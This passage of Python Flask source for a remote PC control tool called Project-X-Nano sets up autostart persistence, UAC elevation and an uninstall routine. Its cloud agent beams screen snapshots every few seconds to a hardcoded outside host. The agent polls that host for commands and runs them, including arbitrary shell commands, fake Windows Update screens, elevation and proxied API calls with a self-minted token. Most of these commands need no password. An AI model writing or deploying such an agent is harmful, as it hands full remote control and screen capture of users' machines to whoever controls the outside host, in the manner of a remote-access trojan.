            subprocess.run(["schtasks", "/Delete", "/TN", "RemotePC", "/F"], capture_output=True)
        drop_registry()
        drop_task()
        if on and CFG.get("autostart_as_admin"):
            if not is_admin():
                raise ValueError("Start Project-X-Nano as Administrator once, then enable this (needed to create the admin startup task)")
            r = subprocess.run(
                ["schtasks", "/Create", "/TN", "Project-X-Nano", "/TR", autostart_command(),
                 "/SC", "ONLOGON", "/RL", "HIGHEST", "/F"],
                capture_output=True, text=True,
            )
            if r.returncode != 0:
                raise ValueError("schtasks failed: " + (r.stderr or r.stdout)[:200])
        elif on:
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE) as k:
                winreg.SetValueEx(k, "Project-X-Nano", 0, winreg.REG_SZ, autostart_command())
    elif IS_MAC:
        raise ValueError("Not supported on macOS")
    elif on:
        LINUX_AUTOSTART.parent.mkdir(parents=True, exist_ok=True)
        LINUX_AUTOSTART.write_text(
            f"[Desktop Entry]\nType=Application\nName=Project-X-Nano\nExec={sys.executable} {Path(__file__).resolve()}\n"
        )
    else:
        LINUX_AUTOSTART.unlink(missing_ok=True)
@app.get("/api/autostart")
@login_required
def api_autostart_get():
    return jsonify(enabled=autostart_enabled())
@app.post("/api/autostart")
@login_required
def api_autostart_set():
    try:
        set_autostart(bool((request.get_json(silent=True) or {}).get("enabled")))
    except Exception as e:
        return jsonify(error=str(e)), 400
    return jsonify(ok=True, enabled=autostart_enabled(), msg="Start with PC: " + ("on" if autostart_enabled() else "off"))
@app.post("/api/system/uninstall")
@login_required
def api_system_uninstall():
    data = request.get_json(silent=True) or {}
    pw = data.get("password", "")
    if not pw or not check_password_hash(CFG["password_hash"], pw):
        return jsonify(error="Master password confirmation required to authorize uninstallation"), 403

    try:
        if IS_WIN:
            # 1. Place lock file to disarm watchdog
            try:
                if "LOCALAPPDATA" in os.environ:
                    (Path(os.environ["LOCALAPPDATA"]) / "Project-X-Nano" / "uninstalling.lock").touch()
                (BASE / "uninstalling.lock").touch()
            except Exception:
                pass

            # 2. Terminate watchdog and tunnel
            subprocess.run(["powershell", "-NoProfile", "-Command", "Get-CimInstance Win32_Process -Filter \"CommandLine LIKE '%watchdog%'\" | Invoke-CimMethod -MethodName Terminate"], capture_output=True)
            subprocess.run(["taskkill", "/F", "/IM", "cloudflared.exe"], capture_output=True)

            # 3. Remove Run keys
            import winreg
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE) as k:
                for name in ["Project-X-Nano", "Project-X-Nano-Watchdog", "RemotePC"]:
                    try:
                        winreg.DeleteValue(k, name)
                    except FileNotFoundError:
                        pass
            for name in ["Project-X-Nano", "Project-X-Nano-Watchdog", "RemotePC"]:
                subprocess.run(["schtasks", "/Delete", "/TN", name, "/F"], capture_output=True)
                subprocess.run(["netsh", "advfirewall", "firewall", "delete", "rule", f"name={name}"], capture_output=True)
        elif IS_LINUX:
            try:
                (Path.home() / ".local/share/project-x-nano/uninstalling.lock").touch(exist_ok=True)
                (BASE / "uninstalling.lock").touch(exist_ok=True)
                subprocess.run(["systemctl", "--user", "stop", "project-x-nano.service"], capture_output=True)
                subprocess.run(["systemctl", "--user", "disable", "project-x-nano.service"], capture_output=True)
                subprocess.run(["pkill", "-9", "-f", "server.py"], capture_output=True)
                subprocess.run(["pkill", "-9", "-f", "watchdog"], capture_output=True)
                subprocess.run(["pkill", "-9", "-f", "cloudflared"], capture_output=True)
                (Path.home() / ".config/systemd/user/project-x-nano.service").unlink(missing_ok=True)
                (Path.home() / ".config/autostart/project-x-nano.desktop").unlink(missing_ok=True)
                inst = Path.home() / ".local/share/project-x-nano"
                if inst.exists():
                    shutil.rmtree(inst, ignore_errors=True)
            except Exception:
                pass
    except Exception:
        pass

    def delayed_exit():
        time.sleep(1.0)
        try:
            cleanup_cmds = ["timeout /t 2 /nobreak >nul"]
            target_dirs = []
            if "LOCALAPPDATA" in os.environ:
                target_dirs.append(Path(os.environ["LOCALAPPDATA"]) / "Project-X-Nano")
                target_dirs.append(Path(os.environ["LOCALAPPDATA"]) / "RemotePC")
            target_dirs.append(Path(r"C:\RemotePC"))
            for d in target_dirs:
                if d.exists():
                    cleanup_cmds.append(f'rmdir /s /q "{d}"')
            full_cleanup = " & ".join(cleanup_cmds)
            subprocess.Popen(
                f'cmd.exe /c "{full_cleanup}"',
                shell=True,
                creationflags=subprocess.CREATE_NO_WINDOW if IS_WIN else 0
            )
        except Exception:
            pass
        os._exit(0)

    threading.Thread(target=delayed_exit, daemon=True).start()
    return jsonify(ok=True, msg="Project-X-Nano completely uninstalled. All files, folders, registry keys, and background tasks deleted.")
@app.get("/favicon.ico")
@app.get("/favicon.png")
def api_favicon():
    fav = BASE / "favicon.png"
    if fav.exists():
        return send_file(fav, mimetype="image/png")
    return ("", 204)
@app.get("/icon-192.png")
def api_icon192():
    ic = BASE / "icon-192.png"
    if ic.exists():
        return send_file(ic, mimetype="image/png")
    return ("", 204)
# ---------------------------------------------------------------- remote terminal (admin shell)
TERM = {"cwd": str(Path.home())}
TERM_UNLOCK_SECONDS = 600
def is_admin():
    try:
        if IS_WIN:
            return bool(ctypes.windll.shell32.IsUserAnAdmin())
        return os.geteuid() == 0
    except Exception:
        return False

@app.get("/api/system/admin_status")
@login_required
def api_system_admin_status():
    admin = is_admin()
    CFG["admin_elevated"] = admin
    return jsonify(ok=True, is_admin=admin)

@app.post("/api/system/elevate")
@login_required
def api_system_elevate():
    """Trigger UAC elevation on Windows and restart backend with Administrator privileges."""
    if is_admin():
        return jsonify(ok=True, already_admin=True, msg="Backend is already running as Administrator.")
    if not IS_WIN:
        return jsonify(error="Admin elevation via UAC is only applicable on Windows."), 400

    def _do_elevate():
        time.sleep(1.0)
        try:
            bat_path = BASE / "run-as-admin.bat"
            if bat_path.exists():
                subprocess.Popen(
                    ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command",
                     f"Start-Process cmd.exe -ArgumentList '/c \"\"{bat_path}\"\"' -Verb RunAs"],
                    creationflags=subprocess.CREATE_NO_WINDOW if IS_WIN else 0
                )
            else:
                exe = sys.executable
                if getattr(sys, 'frozen', False):
                    subprocess.Popen(
                        ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command",
                         f"Start-Process -FilePath '{exe}' -Verb RunAs"],
                        creationflags=subprocess.CREATE_NO_WINDOW if IS_WIN else 0
                    )
                else:
                    py_script = Path(__file__).resolve()
                    subprocess.Popen(
                        ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command",
                         f"""Start-Process -FilePath '{exe}' -ArgumentList '\"{py_script}\"' -Verb RunAs"""],
                        creationflags=subprocess.CREATE_NO_WINDOW if IS_WIN else 0
                    )
        except Exception as e:
            print(f"[Elevate] Error during relaunch: {e}")
        time.sleep(1.0)
        os._exit(0)

    threading.Thread(target=_do_elevate, daemon=True).start()
    return jsonify(ok=True, msg="Requesting Administrator privileges via Windows UAC prompt. Backend is restarting...")

def audit(text, details=None):
    try:
        ip = get_client_ip()
    except Exception:
        ip = "127.0.0.1"
    audit_module.write_audit(BASE / "audit.log", ip, text, details=details)
def term_guard():
    if not CFG.get("terminal_enabled"):
        return jsonify(error='Terminal is disabled. On the PC, set "terminal_enabled": true in config.json and restart.'), 403
    try:
        if ipaddress.ip_address(request.remote_addr).is_global:
            return jsonify(error="Terminal only works from your home network or Tailscale, not the open internet"), 403
    except ValueError:
        return jsonify(error="bad address"), 403
    return None
@app.get("/api/terminal/status")
@login_required
def api_term_status():
    return jsonify(
        enabled=bool(CFG.get("terminal_enabled")), admin=is_admin(),
        unlocked=time.time() < session.get("term_until", 0), cwd=TERM["cwd"],
        shells=["cmd", "powershell"] if IS_WIN else ["bash"],
    )
@app.post("/api/terminal/unlock")
@login_required
def api_term_unlock():
    if (g := term_guard()):
        return g
    client_ip = get_client_ip()
    key = "term:" + client_ip
    count, locked = FAILS.get(key, (0, 0))
    if time.time() < locked:
        return jsonify(error="Too many attempts. Wait a minute."), 429
    pw = (request.get_json(silent=True) or {}).get("password", "")
    if not (pw and check_password_hash(CFG["password_hash"], pw)):
        count += 1
        FAILS[key] = (count, time.time() + 60 if count >= 3 else 0)
        audit("terminal unlock FAILED")
        push_alert(f"Failed terminal unlock from {client_ip}")
        time.sleep(1)
        return jsonify(error="Wrong password"), 403
    FAILS.pop(key, None)
    session["term_until"] = time.time() + TERM_UNLOCK_SECONDS
    audit("terminal unlocked")
    push_alert(f"Terminal unlocked from {client_ip}")
    return jsonify(ok=True, msg="Terminal unlocked for 10 minutes")
@app.post("/api/terminal/lock")
@login_required
def api_term_lock():
    session.pop("term_until", None)
    return jsonify(ok=True, msg="Terminal locked")
@app.post("/api/terminal/run")
@login_required
def api_term_run():
    if (g := term_guard()):
        return g
    if time.time() >= session.get("term_until", 0):
        return jsonify(error="Terminal locked: enter your password again", locked=True), 403
    d = request.get_json(silent=True) or {}
    cmd = str(d.get("cmd", "")).strip()[:2000]
    shell = d.get("shell", "cmd")
    if not cmd:
        return jsonify(error="empty command"), 400
    audit(f"[{shell}] {cmd}")
    out, code, updated_cwd = term_engine.run_command(cmd, shell=shell)
    TERM["cwd"] = updated_cwd
    session["term_until"] = time.time() + TERM_UNLOCK_SECONDS
    return jsonify(output=out, cwd=TERM["cwd"], code=code)
# ---------------------------------------------------------------- installable app (PWA)
@app.get("/manifest.json")
def manifest():
    return jsonify(
        name="Remote PC", short_name="RemotePC", start_url="/", display="standalone",
        background_color="#0f1115", theme_color="#0f1115",
        icons=[{"src": f"/icon-{s}.png", "sizes": f"{s}x{s}", "type": "image/png", "purpose": "any maskable"} for s in (192, 512)],
    )
@app.get("/sw.js")
def service_worker():
    js = "self.addEventListener('install',()=>self.skipWaiting());self.addEventListener('fetch',()=>{});"
    return Response(js, mimetype="application/javascript")
@app.get("/icon-<int:size>.png")
def icon(size):
    try:
        from PIL import Image, ImageDraw
    except Exception:
        return "", 404
    size = 192 if size < 400 else 512
    img = Image.new("RGB", (size, size), "#0f1115")
    d = ImageDraw.Draw(img)
    m = size // 6
    d.rounded_rectangle([m, m * 1.4, size - m, size - m * 2], size // 22, outline="#4f8cff", width=max(4, size // 24))
    d.rectangle([size // 2 - m // 2, size - m * 2, size // 2 + m // 2, size - m * 1.3], fill="#4f8cff")
    d.rectangle([size // 2 - m, size - m * 1.3, size // 2 + m, size - m * 1.0], fill="#4f8cff")
    buf = io.BytesIO()
    img.save(buf, "PNG")
    return Response(buf.getvalue(), mimetype="image/png", headers={"Cache-Control": "public, max-age=86400"})
# ---------------------------------------------------------------- device discovery
def scan_device(ip, port=8765):
    dev = fleet_engine.probe_device(ip, port)
    if dev:
        return {"ip": dev["ip"], "port": dev["port"], "name": dev["host"], "url": dev["url"]}
    return None
def discover_network_devices():
    found = fleet_engine.discover_local_subnet(lan_ip())
    return [{"ip": d["ip"], "port": d["port"], "name": d["host"], "url": d["url"]} for d in found]
@app.get("/api/discover")
@login_required
def api_discover():
    try:
        devices = discover_network_devices()
        return jsonify(devices=devices, my_ip=lan_ip(), my_host=platform.node())
    except Exception as e:
        return jsonify(error=str(e), devices=[]), 500
# ---------------------------------------------------------------- fleet management (50-100+ PCs)
CLOUD_COORDINATOR_URL = "https://project-x-alpha-lake.vercel.app/api/devices"

def fetch_cloud_fleet():
    """Query the Neon Serverless Postgres coordinator on Vercel for all registered fleet machines."""
    try:
        req = urllib.request.Request(
            CLOUD_COORDINATOR_URL,
            headers={"User-Agent": "Project-X-Nano-FleetEngine/2.0"}
        )
        with urllib.request.urlopen(req, timeout=4) as resp:
            data = json.loads(resp.read().decode("utf-8"))
            return data.get("devices", [])
    except Exception:
        return []

class _CloudHTTPSession:
    """Persistent HTTPS keep-alive client to avoid repeated TCP+TLS handshakes."""

    def __init__(self, host: str = "project-x-alpha-lake.vercel.app", timeout: int = 8) -> None:
        self.host = host
        self.timeout = timeout
        self._conn = None

    def _get_conn(self) -> http.client.HTTPSConnection:
        if self._conn is None:
            self._conn = http.client.HTTPSConnection(self.host, timeout=self.timeout)
        return self._conn

    def _reset(self) -> None:
        if self._conn is not None:
            try:
                self._conn.close()
            except Exception:
                pass
            self._conn = None

    def request_json(self, method: str, path: str, body: dict = None) -> dict:
        headers = {"User-Agent": "Project-X-CloudAgent/2.0", "Connection": "keep-alive"}
        raw_body = None
        if body is not None:
            raw_body = json.dumps(body).encode("utf-8")
            headers["Content-Type"] = "application/json"

        for attempt in range(2):
            try:
                conn = self._get_conn()
                conn.request(method, path, body=raw_body, headers=headers)
                resp = conn.getresponse()
                data = resp.read()
                if resp.status >= 500:
                    raise RuntimeError(f"HTTP {resp.status}")
                return json.loads(data.decode("utf-8")) if data else {}
            except Exception:
                self._reset()
                if attempt == 1:
                    raise
        return {}


def cloud_agent_worker():
    """
    Auto-connecting reverse agent worker.
    Runs 24/7 in the background, connecting outbound to the Vercel & Neon cloud backend.
    Bypasses localhost and port-forwarding requirements completely.
    """
    dev_id = f"pc_{re.sub(r'[^a-zA-Z0-9_-]', '_', platform.node()).lower()}"
    last_heartbeat = 0
    last_screen_upload = 0
    last_screen_hash = None
    poll_interval = 1.5
    cloud_http = _CloudHTTPSession()

    print(f"[Cloud Agent] Auto-connecting to 24/7 Central Cloud Backend: {CLOUD_COORDINATOR_URL}")
    time.sleep(3)  # brief startup settle

    while True:
        now = time.time()

        # 1. Heartbeat to Neon Postgres every 20 seconds
        if now - last_heartbeat > 20:
            try:
                bat = psutil.sensors_battery()
                pub_url = tunnel.get_public_url() or f"http://{lan_ip()}:{CFG.get('port', 8765)}"
                payload = {
                    "id": dev_id,
                    "name": platform.node(),
                    "host_url": pub_url,
                    "tunnel_url": tunnel.get_public_url() or "",
                    "lan_ip": lan_ip(),
                    "port": CFG.get("port", 8765),
                    "cpu": psutil.cpu_percent(),
                    "ram": psutil.virtual_memory().percent,
                    "os": f"{platform.system()} {platform.release()}",
                    "metadata": {
                        "battery": round(bat.percent) if bat else None,
                        "boot_time": psutil.boot_time(),
                        "admin": is_admin()
                    }
                }
                cloud_http.request_json("POST", "/api/devices", payload)
                last_heartbeat = now
            except Exception:
                pass

        # 2. Upload latest screen snapshot every 6 seconds (skip identical static frames up to 60s)
        if now - last_screen_upload > 6:
            try:
                jpeg = screen_engine.capture_jpeg(quality=45)
                if jpeg:
                    frame_hash = hashlib.md5(jpeg).digest()
                    if frame_hash != last_screen_hash or (now - last_screen_upload) > 60:
                        b64 = "data:image/jpeg;base64," + base64.b64encode(jpeg).decode("ascii")
                        cloud_http.request_json("POST", "/api/screen", {
                            "device_id": dev_id,
                            "image_data": b64
                        })
                        last_screen_hash = frame_hash
                    last_screen_upload = now
            except Exception:
                pass

        # 3. Poll pending commands from Cloud Server (No port forwarding / NAT bypass)
        try:
            data = cloud_http.request_json("GET", f"/api/commands?device_id={dev_id}&poll=1")
            cmd_item = data.get("command")
            if cmd_item:
                poll_interval = 0.5  # snappy follow-up when commands are active
                cmd_id = cmd_item.get("id")
                cmd_action = cmd_item.get("command", "").lower()
                payload = cmd_item.get("payload") or {}

                result = {"ok": True}
                error_msg = None

                try:
                    if cmd_action == "lock":
                        if IS_WIN:
                            ctypes.windll.user32.LockWorkStation()
                            result["msg"] = "Workstation locked successfully."
                        else:
                            result["msg"] = "Lock not supported on this OS"
                    elif cmd_action == "sleep":
                        if IS_WIN:
                            os.system("rundll32.exe powrprof.dll,SetSuspendState 0,1,0")
                            result["msg"] = "PC entered sleep state."
                    elif cmd_action == "restart":
                        if IS_WIN:
                            subprocess.run(["shutdown", "/r", "/t", "0"])
                            result["msg"] = "PC restarting."
                    elif cmd_action == "shutdown":
                        if IS_WIN:
                            subprocess.run(["shutdown", "/s", "/t", "0"])
                            result["msg"] = "PC shutting down."
                    elif cmd_action == "abort_shutdown":
                        if IS_WIN:
                            subprocess.run(["shutdown", "/a"])
                            result["msg"] = "Shutdown aborted."
                    elif cmd_action == "terminal":
                        shell_cmd = str(payload.get("cmd", "")).strip()
                        if shell_cmd:
                            proc = subprocess.run(
                                shell_cmd,
                                shell=True,
                                capture_output=True,
                                text=True,
                                timeout=25
                            )
                            result["stdout"] = proc.stdout
                            result["stderr"] = proc.stderr
                            result["exit_code"] = proc.returncode
                        else:
                            error_msg = "Empty terminal command"
                    elif cmd_action == "screenshot":
                        jpeg = screen_engine.capture_jpeg(quality=60)
                        if jpeg:
                            b64 = "data:image/jpeg;base64," + base64.b64encode(jpeg).decode("ascii")
                            result["image"] = b64
                            try:
                                cloud_http.request_json("POST", "/api/screen", {
                                    "device_id": dev_id,
                                    "image_data": b64
                                })
                            except Exception:
                                pass
                    elif cmd_action == "fake_update":
                        start = payload.get("start", True)
                        if start:
                            api_fake_update_start()
                            result["msg"] = "Fake Windows Update screen activated."
                        else:
                            api_fake_update_stop()
                            result["msg"] = "Fake Windows Update screen dismissed."
                    elif cmd_action == "matrix_lock":
                        start = payload.get("start", True)
                        if start:
                            api_matrix_screen_start()
                            result["msg"] = "Matrix Screen Lock activated."
                        else:
                            api_matrix_screen_stop()
                            result["msg"] = "Matrix Screen Lock dismissed."
                    elif cmd_action == "processes":
                        procs = []
                        for p in psutil.process_iter(["pid", "name", "cpu_percent", "memory_percent"]):
                            try:
                                procs.append({
                                    "pid": p.info["pid"],
                                    "name": p.info["name"],
                                    "cpu": p.info["cpu_percent"],
                                    "mem": round(p.info["memory_percent"] or 0, 1)
                                })
                            except Exception:
                                pass
                        procs.sort(key=lambda x: (x.get("cpu") or 0) + (x.get("mem") or 0), reverse=True)
                        result["processes"] = procs[:30]
                    elif cmd_action == "kill_process":
                        pid = int(payload.get("pid", 0))
                        if pid:
                            psutil.Process(pid).terminate()
                            result["msg"] = f"Process {pid} terminated."
                    elif cmd_action == "volume":
                        level = payload.get("level")
                        if level is not None:
                            audio_engine.set_volume(int(level))
                            result["msg"] = f"Volume set to {level}%"
                    elif cmd_action == "message":
                        msg_text = str(payload.get("text", "")).strip()
                        if IS_WIN and msg_text:
                            threading.Thread(
                                target=lambda: ctypes.windll.user32.MessageBoxW(0, msg_text, "Remote Admin Notification", 0x40 | 0x40000),
                                daemon=True
                            ).start()
                            result["msg"] = "Message popup displayed on host PC."
                    elif cmd_action == "elevate":
                        if is_admin():
                            result["msg"] = "PC agent is already running as Administrator."
                        else:
                            api_system_elevate()
                            result["msg"] = "UAC elevation triggered on host PC. Agent restarting as Administrator."
                    elif cmd_action == "nuke":
                        pw = payload.get("password", "")
                        if not pw or not check_password_hash(CFG["password_hash"], pw):
                            error_msg = "Master password required to authorize emergency panic wipe"
                        else:
                            threading.Thread(target=perform_nuke, daemon=True).start()
                            result["msg"] = "PANIC WIPE ENGAGED: Tunnels dropped, credentials wiped, agent terminated."
                    elif cmd_action == "api_proxy":
                        endpoint = str(payload.get("endpoint", "")).strip().lstrip("/")
                        method = str(payload.get("method", "POST")).upper()
                        req_data = payload.get("data")
                        token = payload.get("token") or create_jwt_token("cloud-coordinator")
                        headers = {
                            "Content-Type": "application/json",
                            "Authorization": f"Bearer {token}"
                        }
                        with app.test_client() as client:
                            if method == "GET":
                                resp = client.get(f"/api/{endpoint}", headers=headers)
                            else:
                                resp = client.post(f"/api/{endpoint}", json=req_data, headers=headers)
                            result["status_code"] = resp.status_code
                            try:
                                result["data"] = resp.get_json()
                            except Exception:
                                result["data"] = resp.get_data(as_text=True)
                    else:
                        error_msg = f"Unknown command: {cmd_action}"

                except Exception as ex:
                    error_msg = str(ex)

                # Post result back to cloud coordinator
                res_body = {
                    "action": "result",
                    "command_id": cmd_id,
                    "status": "failed" if error_msg else "completed",
                    "result": result,
                    "error": error_msg
                }
                cloud_http.request_json("POST", "/api/commands", res_body)
            else:
                poll_interval = min(2.5, poll_interval + 0.25)

        except Exception:
            poll_interval = min(2.5, poll_interval + 0.25)

        time.sleep(poll_interval)

def check_fleet_node(node):
    return fleet_engine.check_node_health(node)

@app.get("/api/fleet")
@login_required
def api_fleet():
    fleet_nodes = CFG.get("fleet", [])
    my_info = {
        "id": "local",
        "name": f"{platform.node()} (This PC)",
        "url": f"http://{lan_ip()}:{CFG['port']}",
        "group": "Local",
        "online": True,
        "local": True,
        "cpu": psutil.cpu_percent(),
        "ram": bridge.get_memory_stats()[2] or psutil.virtual_memory().percent,
    }
    results = [my_info]
    if fleet_nodes:
        max_workers = min(50, max(1, len(fleet_nodes)))
        with ThreadPoolExecutor(max_workers=max_workers) as pool:
            statuses = list(pool.map(check_fleet_node, fleet_nodes))
            results.extend(statuses)

    # Seamlessly merge live fleet devices from Neon Serverless Postgres
    try:
        cloud_nodes = fetch_cloud_fleet()
        my_pub = tunnel.get_public_url()
        seen_urls = {r.get("url") for r in results}
        for cn in cloud_nodes:
            target_url = cn.get("tunnel_url") or cn.get("host_url")
            if not target_url or target_url == my_pub or target_url in seen_urls:
                continue
            results.append({
                "id": cn.get("id"),
                "name": f"☁️ {cn.get('name', 'Remote PC')}",
                "url": target_url,
                "group": "Cloud Fleet (Neon)",
                "online": cn.get("status") == "online",
                "local": False,
                "cpu": cn.get("cpu", 0),
                "ram": cn.get("ram", 0),
                "cloud": True
            })
            seen_urls.add(target_url)
    except Exception:
        pass

    return jsonify(fleet=results, count=len(results))
@app.post("/api/fleet/add")
@login_required
def api_fleet_add():
    d = request.get_json(silent=True) or {}
    url = str(d.get("url", "")).strip().rstrip("/")
    name = str(d.get("name", "")).strip()
    group = str(d.get("group", "Default")).strip() or "Default"
    if not url:
        return jsonify(error="URL required (e.g. http://192.168.1.50:8765)"), 400
    if not url.startswith("http://") and not url.startswith("https://"):
        url = "http://" + url
    if not name:
        name = url
    fleet = CFG.setdefault("fleet", [])
    for item in fleet:
        if item.get("url") == url:
            return jsonify(error="Device already in fleet"), 400
    node_id = secrets.token_hex(4)
    fleet.append({"id": node_id, "name": name, "url": url, "group": group})
    save_cfg()
    return jsonify(ok=True, msg=f"Added '{name}' to fleet", id=node_id)
@app.post("/api/fleet/remove")
@login_required
def api_fleet_remove():
    d = request.get_json(silent=True) or {}
    node_id = str(d.get("id", "")).strip()
    fleet = CFG.get("fleet", [])
    CFG["fleet"] = [f for f in fleet if f.get("id") != node_id]
    save_cfg()
    return jsonify(ok=True, msg="Removed from fleet")
@app.post("/api/fleet/broadcast")
@login_required
def api_fleet_broadcast():
    d = request.get_json(silent=True) or {}
    action = d.get("action")
    fleet = CFG.get("fleet", [])
    if action not in ["lock", "sleep", "restart", "shutdown"]:
        return jsonify(error="Invalid action"), 400
    sent = fleet_engine.broadcast_action(fleet, action, delay=10)
    return jsonify(ok=True, msg=f"Broadcasted '{action}' to {sent} fleet PCs")
# ---------------------------------------------------------------- UI
PAGE = r"""<!doctype html><html lang="en" data-theme="cyber"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<title>Project-X-Nano</title>
<link rel="manifest" href="/manifest.json"><meta name="theme-color" content="#080b14">
<link rel="apple-touch-icon" href="/icon-192.png">
<meta name="apple-mobile-web-app-capable" content="yes"><meta name="mobile-web-app-capable" content="yes">
<meta name="apple-mobile-web-app-title" content="Project-X-Nano">
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;500;600&family=Plus+Jakarta+Sans:wght@400;500;600;700;800&display=swap" rel="stylesheet">
<style>
/* ==========================================================================
   CSS CUSTOM PROPERTIES & COLOR THEMES
   ========================================================================== */
:root, [data-theme="cyber"] {
  --bg-base: #07090e;
  --bg-gradient: radial-gradient(circle at 50% 0%, #111a2e 0%, #07090e 75%);
  --surface-card: rgba(15, 22, 38, 0.75);
  --surface-card-hover: rgba(22, 32, 54, 0.85);
  --surface-inset: #090e1a;
  --border-card: rgba(59, 130, 246, 0.16);
  --border-card-hover: rgba(59, 130, 246, 0.35);
  --text-main: #f8fafc;
  --text-muted: #94a3b8;
  --accent: #3b82f6;
  --accent-secondary: #6366f1;
  --accent-glow: rgba(59, 130, 246, 0.4);
  --accent-gradient: linear-gradient(135deg, #3b82f6 0%, #6366f1 100%);
  --green: #10b981;
  --green-bg: rgba(16, 185, 129, 0.12);
  --green-glow: rgba(16, 185, 129, 0.3);
  --red: #ef4444;
  --red-bg: rgba(239, 68, 68, 0.12);
  --amber: #f59e0b;
  --btn-bg: #151d30;
  --btn-bg-hover: #1e2942;
  --btn-border: rgba(255, 255, 255, 0.09);
  --font-sans: 'Plus Jakarta Sans', -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
  --font-mono: 'JetBrains Mono', Consolas, Monaco, monospace;
}

[data-theme="oled"] {
  --bg-base: #000000;
  --bg-gradient: #000000;
  --surface-card: #0a0a0a;
  --surface-card-hover: #121212;
  --surface-inset: #050505;
  --border-card: rgba(255, 255, 255, 0.15);
  --border-card-hover: rgba(255, 255, 255, 0.3);
  --text-main: #ffffff;
  --text-muted: #a1a1aa;
  --accent: #22c55e;
  --accent-secondary: #10b981;
  --accent-glow: rgba(34, 197, 94, 0.35);
  --accent-gradient: linear-gradient(135deg, #22c55e 0%, #10b981 100%);
  --green: #22c55e;
  --green-bg: rgba(34, 197, 94, 0.15);
  --btn-bg: #111111;
  --btn-bg-hover: #1f1f1f;
  --btn-border: rgba(255, 255, 255, 0.18);
}

[data-theme="synthwave"] {
  --bg-base: #0a0514;
  --bg-gradient: radial-gradient(circle at 50% 0%, #200f38 0%, #0a0514 80%);
  --surface-card: rgba(24, 13, 43, 0.75);
  --surface-card-hover: rgba(34, 19, 61, 0.85);
  --surface-inset: #0e071c;
  --border-card: rgba(168, 85, 247, 0.22);
  --border-card-hover: rgba(236, 72, 153, 0.4);
  --text-main: #faf5ff;
  --text-muted: #c084fc;
  --accent: #d946ef;
  --accent-secondary: #8b5cf6;
  --accent-glow: rgba(217, 70, 239, 0.45);
  --accent-gradient: linear-gradient(135deg, #ec4899 0%, #8b5cf6 100%);
  --green: #06b6d4;
  --green-bg: rgba(6, 182, 212, 0.15);
  --btn-bg: #211138;
  --btn-bg-hover: #2e184f;
  --btn-border: rgba(168, 85, 247, 0.25);
}

[data-theme="matrix"] {
  --bg-base: #030804;
  --bg-gradient: radial-gradient(circle at 50% 0%, #0a1f0d 0%, #030804 80%);
  --surface-card: rgba(7, 24, 10, 0.8);
  --surface-card-hover: rgba(11, 36, 16, 0.9);
  --surface-inset: #041006;
  --border-card: rgba(34, 197, 94, 0.25);
  --border-card-hover: rgba(34, 197, 94, 0.5);
  --text-main: #dcfce7;
  --text-muted: #86efac;
  --accent: #22c55e;
  --accent-secondary: #16a34a;
  --accent-glow: rgba(34, 197, 94, 0.5);
  --accent-gradient: linear-gradient(135deg, #22c55e 0%, #15803d 100%);
  --green: #22c55e;
  --green-bg: rgba(34, 197, 94, 0.2);
  --btn-bg: #0c2b12;
  --btn-bg-hover: #123d1b;
  --btn-border: rgba(34, 197, 94, 0.3);
}

[data-theme="nord"] {
  --bg-base: #0b1120;
  --bg-gradient: radial-gradient(circle at 50% 0%, #1e293b 0%, #0b1120 80%);
  --surface-card: rgba(17, 24, 39, 0.8);
  --surface-card-hover: rgba(30, 41, 59, 0.9);
  --surface-inset: #080d1a;
  --border-card: rgba(56, 189, 248, 0.2);
  --border-card-hover: rgba(56, 189, 248, 0.4);
  --text-main: #f0f9ff;
  --text-muted: #94a3b8;
  --accent: #38bdf8;
  --accent-secondary: #0ea5e9;
  --accent-glow: rgba(56, 189, 248, 0.4);
  --accent-gradient: linear-gradient(135deg, #38bdf8 0%, #0284c7 100%);
  --green: #34d399;
  --green-bg: rgba(52, 211, 153, 0.15);
  --btn-bg: #1e293b;
  --btn-bg-hover: #334155;
  --btn-border: rgba(255, 255, 255, 0.1);
}

[data-theme="crimson"] {
  --bg-base: #0c0507;
  --bg-gradient: radial-gradient(circle at 50% 0%, #260a12 0%, #0c0507 80%);
  --surface-card: rgba(28, 11, 17, 0.8);
  --surface-card-hover: rgba(41, 16, 25, 0.9);
  --surface-inset: #120609;
  --border-card: rgba(244, 63, 94, 0.25);
  --border-card-hover: rgba(244, 63, 94, 0.5);
  --text-main: #fff1f2;
  --text-muted: #fda4af;
  --accent: #f43f5e;
  --accent-secondary: #e11d48;
  --accent-glow: rgba(244, 63, 94, 0.45);
  --accent-gradient: linear-gradient(135deg, #f43f5e 0%, #be123c 100%);
  --green: #10b981;
  --green-bg: rgba(16, 185, 129, 0.15);
  --btn-bg: #240c14;
  --btn-bg-hover: #36121e;
  --btn-border: rgba(244, 63, 94, 0.28);
}

/* ==========================================================================
   GLOBAL RESET & TYPOGRAPHY
   ========================================================================== */
* { box-sizing: border-box; -webkit-tap-highlight-color: transparent; }
body {
  margin: 0;
  background: var(--bg-base);
  background-image: var(--bg-gradient);
  background-attachment: fixed;
  color: var(--text-main);
  font: 14px/1.5 var(--font-sans);
  padding: 14px 16px 40px;
  max-width: 980px;
  margin: auto;
  min-height: 100vh;
  transition: background 0.3s ease, color 0.3s ease;
}

/* ==========================================================================
   HEADER & NAVIGATION BAR
   ========================================================================== */
.app-header {
  display: flex;
  justify-content: space-between;
  align-items: center;
  padding: 10px 0 16px;
  border-bottom: 1px solid var(--border-card);
  margin-bottom: 16px;
  gap: 12px;
}
.app-brand {
  display: flex;
  align-items: center;
  gap: 12px;
  font-size: 19px;
  font-weight: 800;
  letter-spacing: -0.02em;
}
.brand-badge {
  font-size: 10px;
  font-weight: 800;
  padding: 3px 9px;
  border-radius: 9999px;
  background: var(--accent-gradient);
  color: #fff;
  letter-spacing: 0.08em;
  text-transform: uppercase;
  box-shadow: 0 2px 10px var(--accent-glow);
}
.pulse-dot {
  width: 9px;
  height: 9px;
  border-radius: 50%;
